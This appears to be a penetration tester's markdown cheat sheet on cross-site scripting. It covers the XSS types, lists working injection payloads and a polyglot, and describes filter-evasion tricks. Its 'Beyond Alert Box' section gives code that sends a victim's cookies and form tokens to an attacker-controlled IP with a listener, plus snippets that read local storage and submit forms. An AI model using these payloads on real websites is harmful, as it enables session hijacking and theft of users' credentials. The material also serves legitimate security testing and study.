# XSS

- Cross Site Scripting
- Injecting JavaScript into a web page
- Renders in victims browser
  - Steal Creds
  - Pwn Browser
  - Steal Cookies
  - Steal anything really
  - Keylogger
  - Phishing 

## Types

### Persistent

- Stored in the application
- Inject once  > affect multiple users 
- Example store `<script>alert(1)</script>`in a blog post

### Non Persistent

- Injection originates from the HTTP request
- GET/POST
- May need Social Engineering to inject the malicious JS into the browser 
- Example

```
https://blah.com/xss.php?param=<script>alert(1)</script>
```

### DOM

- Injected into the DOM

  - Doesn't come from the server 
  - Generated in client side by native JS code

- 3 Main Sinks

  - Document 
    - Native JS updates the current document with data controlled or provided by the attacker 
    - For example, value of param gets stored in a variable for later use
      - Username Hello + param

  ```
  https://blah.com/xss.html?param=<img+src+onerror=alert(1)>
  ```

  - Location
    - Native JS updates the location of the document with data controlled or provided by the attacker 
    - Rather than redirect to another location you can execute JS 

  ```
  https://blah.com/xss.html?redirect=javascript:alert(1)
  ```

  - Execution
    - Native JS updates code flow with date controlled or provided by the attacker

```
https://blah.com/xss.html?param=alert(1)
```

### Self XSS

- Can be a mixture of the above but XSS only renders for the user
  - Can't inject it for mass exploit
  - Can't social engineer a user by clicking a link beyond asking them to type it out 
- Can sometimes be injected via CSRF attacks



## Identification

### Basic

```
<script>console.log(1)</script> #Good for production sites or where you can't delete the payload and don't want alertboxes everywhere 
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert('xss')>
#"><img src=/ onerror=alert(1)>
-(confirm)(document.domain)//
;alert(1);//
```

### Breaking out 

```
"/>
```

### XSS Ploygots

- XSS vector executable within various injection contexts in it's raw form

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

```

<https://github.com/0xsobky/HackVault/wiki/Unleashing-an-Ultimate-XSS-Polyglot>

## Filter Evasion

- Identify what is being blocked
- Use different encodings
- URL encode
- Malformed Tags
- Nest
  - `<scr<script>ipt>alert(1)</scr</script>ipt>`
- Brute force event handlers - what hasn't been blocked?
  - <https://github.com/s0md3v/AwesomeXSS/blob/master/Database/event-handlers.md>
  - <http://pastebin.com/raw/WwcBmz5J>
- Look at the many XSS filter evasion cheat sheets
  - [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS Injection)
  - <https://www.owasp.org/index.php/XSS_Filter_Evasion_Cheat_Sheet>
  - <https://gist.github.com/rvrsh3ll/09a8b933291f9f98e8ec>
  - <https://github.com/s0md3v/AwesomeXSS>

## Beyond Alert Box

- Extract information from XSS

```
new Image().src='http://ip/blah/'+document.cookie
var test = document.getElementByID('<ID>').getElementsByTagName('a')[0].innerHTML;
var str= test.substring(0,50);
```

```
python -m SimpleHTTPServer 8899
test'><script>new Image().src="http://xx.xx.xx.xx:8899/test.php?output="+document.forms[0]['token'].value;</script>
```

- Other reading data from forms

```
document.forms
document.forms[0] #first form
document.forms[0]['username']
document.forms[0]['username'].value
```

- Extracting Data from local storage

```
localStorage.getItem('ITEM'); # where ITEM is the item name
```

- Filling in a form

```
document.forms[0]['username'].value = "test"
```

- Submitting form

```
document.forms[0]['dologin'.click()] #dologin is the name of the submit button
document.forms[1].submit()
```

- Other Stuff

  ```
  document.getElementsByName('name')[0].value
  document.getElementByID('id').innerHTML
  ```

### Resources

<https://brutelogic.com.br/blog/dom-based-xss-the-3-sinks/>



